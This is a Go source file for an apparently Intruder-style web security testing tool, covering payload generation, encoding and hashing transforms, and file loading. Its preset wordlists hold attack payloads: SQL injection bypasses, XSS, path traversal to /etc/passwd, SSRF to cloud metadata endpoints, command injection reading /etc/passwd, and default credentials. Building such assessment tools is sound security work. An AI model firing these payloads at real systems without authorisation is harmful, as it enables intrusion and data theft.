package intruder

import (
	"bufio"
	"crypto/md5"  //nolint:gosec // offered as a payload transform, not for security
	"crypto/sha1" //nolint:gosec // offered as a payload transform, not for security
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io"
	"net/url"
	"os"
	"strings"
)

// PayloadSpec describes how to produce one payload set, either from an explicit
// list or by generating a numeric range. Exactly one mode is used: if Numbers
// is non-nil it takes precedence, otherwise List is used.
type PayloadSpec struct {
	// List is an explicit set of payloads (one per line in the UI).
	List []string `json:"list"`
	// Numbers, when set, generates a numeric sequence.
	Numbers *NumberRange `json:"numbers,omitempty"`
	// Processors are applied in order to every generated payload.
	Processors []Processor `json:"processors,omitempty"`
}

// NumberRange generates From, From+Step, … up to and including To (when the
// step lands on it). Step defaults to 1; a From greater than To with a
// positive step yields nothing.
type NumberRange struct {
	From int `json:"from"`
	To   int `json:"to"`
	Step int `json:"step"`
	// Pad, when > 0, zero-pads each number to that width ("007").
	Pad int `json:"pad"`
}

// Processor names a transform applied to each payload value. Unknown or empty
// processors are treated as identity.
type Processor string

const (
	ProcNone         Processor = ""
	ProcURLEncode    Processor = "url"
	ProcURLDecode    Processor = "urldecode"
	ProcBase64       Processor = "base64"
	ProcBase64Decode Processor = "base64decode"
	ProcHex          Processor = "hex"
	ProcHexDecode    Processor = "hexdecode"
	ProcLower        Processor = "lower"
	ProcUpper        Processor = "upper"
	ProcReverse      Processor = "reverse"
	ProcMD5          Processor = "md5"
	ProcSHA1         Processor = "sha1"
	ProcSHA256       Processor = "sha256"
)

// Generate expands a spec into concrete payloads, with processors applied.
func (s PayloadSpec) Generate() []string {
	var base []string
	if s.Numbers != nil {
		base = s.Numbers.expand()
	} else {
		base = append(base, s.List...)
	}
	if len(s.Processors) == 0 {
		return base
	}
	out := make([]string, len(base))
	for i, v := range base {
		out[i] = ApplyProcessors(v, s.Processors)
	}
	return out
}

func (r NumberRange) expand() []string {
	step := r.Step
	if step == 0 {
		step = 1
	}
	var out []string
	// Bound the count so a pathological range can't allocate without limit.
	const maxCount = 1_000_000
	n := 0
	if step > 0 {
		for v := r.From; v <= r.To && n < maxCount; v += step {
			out = append(out, r.format(v))
			n++
		}
	} else {
		for v := r.From; v >= r.To && n < maxCount; v += step {
			out = append(out, r.format(v))
			n++
		}
	}
	return out
}

func (r NumberRange) format(v int) string {
	if r.Pad > 0 {
		return fmt.Sprintf("%0*d", r.Pad, v)
	}
	return fmt.Sprintf("%d", v)
}

// ApplyProcessors runs each processor over value in order.
func ApplyProcessors(value string, procs []Processor) string {
	for _, p := range procs {
		value = applyOne(value, p)
	}
	return value
}

func applyOne(value string, p Processor) string {
	switch p {
	case ProcURLEncode:
		return url.QueryEscape(value)
	case ProcURLDecode:
		if unescaped, err := url.QueryUnescape(value); err == nil {
			return unescaped
		}
		return value
	case ProcBase64:
		return base64.StdEncoding.EncodeToString([]byte(value))
	case ProcBase64Decode:
		if dec, err := base64.StdEncoding.DecodeString(value); err == nil {
			return string(dec)
		}
		return value
	case ProcHex:
		return hex.EncodeToString([]byte(value))
	case ProcHexDecode:
		if dec, err := hex.DecodeString(strings.TrimPrefix(value, "0x")); err == nil {
			return string(dec)
		}
		return value
	case ProcLower:
		return strings.ToLower(value)
	case ProcUpper:
		return strings.ToUpper(value)
	case ProcReverse:
		runes := []rune(value)
		for i, j := 0, len(runes)-1; i < j; i, j = i+1, j-1 {
			runes[i], runes[j] = runes[j], runes[i]
		}
		return string(runes)
	case ProcMD5:
		sum := md5.Sum([]byte(value)) //nolint:gosec
		return hex.EncodeToString(sum[:])
	case ProcSHA1:
		sum := sha1.Sum([]byte(value)) //nolint:gosec
		return hex.EncodeToString(sum[:])
	case ProcSHA256:
		sum := sha256.Sum256([]byte(value))
		return hex.EncodeToString(sum[:])
	default:
		return value
	}
}

// Preset wordlists for security assessment and fuzzing.
var presetWordlists = map[string][]string{
	"sqli_auth_bypass": {
		`' OR '1'='1`,
		`' OR 1=1--`,
		`' OR 1=1#`,
		`" OR "1"="1`,
		`admin'--`,
		`' OR ''='`,
		`') OR ('1'='1--`,
		`' UNION SELECT NULL--`,
		`admin' #`,
		`' OR 1=1/*`,
	},
	"xss_basic": {
		`<script>alert(1)</script>`,
		`"><script>alert(1)</script>`,
		`<img src=x onerror=alert(1)>`,
		`"><img src=x onerror=alert(1)>`,
		`<svg onload=alert(1)>`,
		`javascript:alert(1)`,
		`'"><svg/onload=alert(1)>`,
		`<body onload=alert(1)>`,
		`<iframe src="javascript:alert(1)">`,
	},
	"path_traversal": {
		`../../../../etc/passwd`,
		`..%2f..%2f..%2f..%2fetc%2fpasswd`,
		`....//....//....//....//etc/passwd`,
		`/etc/passwd`,
		`C:\Windows\win.ini`,
		`..\..\..\..\Windows\win.ini`,
		`%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd`,
		`/proc/self/environ`,
	},
	"ssrf_internal": {
		`http://127.0.0.1`,
		`http://localhost`,
		`http://169.254.169.254/latest/meta-data/`,
		`http://[::1]`,
		`http://0.0.0.0`,
		`http://127.0.0.1:8080`,
		`http://127.0.0.1:22`,
		`http://metadata.google.internal/computeMetadata/v1/`,
	},
	"common_usernames": {
		`admin`,
		`administrator`,
		`root`,
		`user`,
		`guest`,
		`test`,
		`operator`,
		`support`,
		`demo`,
		`api`,
		`dev`,
		`service`,
		`backup`,
	},
	"common_passwords": {
		`123456`,
		`password`,
		`12345678`,
		`admin`,
		`123456789`,
		`12345`,
		`1234`,
		`password123`,
		`root`,
		`test`,
		`guest`,
		`letmein`,
		`welcome`,
		`master`,
	},
	"cmd_injection": {
		`; id`,
		`| id`,
		`$(id)`,
		"`id`",
		`; whoami`,
		`& whoami`,
		`| whoami`,
		`; cat /etc/passwd`,
	},
	"json_fuzz": {
		`null`,
		`true`,
		`false`,
		`{}`,
		`[]`,
		`-1`,
		`0`,
		`999999999999999999999`,
		`""`,
		`{"$gt":""}`,
	},
}

// GetPresetWordlists returns a copy of all available built-in wordlists.
func GetPresetWordlists() map[string][]string {
	out := make(map[string][]string, len(presetWordlists))
	for k, v := range presetWordlists {
		out[k] = append([]string(nil), v...)
	}
	return out
}

// GetPresetWordlist returns the slice of string payloads for a given preset key.
func GetPresetWordlist(key string) []string {
	if list, ok := presetWordlists[key]; ok {
		return append([]string(nil), list...)
	}
	return nil
}

// MaxPayloadFileLineLimit caps how many payload lines are read into memory.
const MaxPayloadFileLineLimit = 100_000

// LoadPayloadLines reads newline-delimited payloads from a reader.
func LoadPayloadLines(r io.Reader, maxLines int) ([]string, error) {
	if maxLines <= 0 {
		maxLines = MaxPayloadFileLineLimit
	}
	scanner := bufio.NewScanner(r)
	buf := make([]byte, 64*1024)
	scanner.Buffer(buf, 1024*1024)

	var lines []string
	for scanner.Scan() {
		line := strings.TrimRight(scanner.Text(), "\r\n")
		lines = append(lines, line)
		if len(lines) >= maxLines {
			break
		}
	}
	if err := scanner.Err(); err != nil {
		return lines, err
	}
	return lines, nil
}

// LoadPayloadFile reads newline-delimited payloads from a file path.
func LoadPayloadFile(path string, maxLines int) ([]string, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	return LoadPayloadLines(f, maxLines)
}
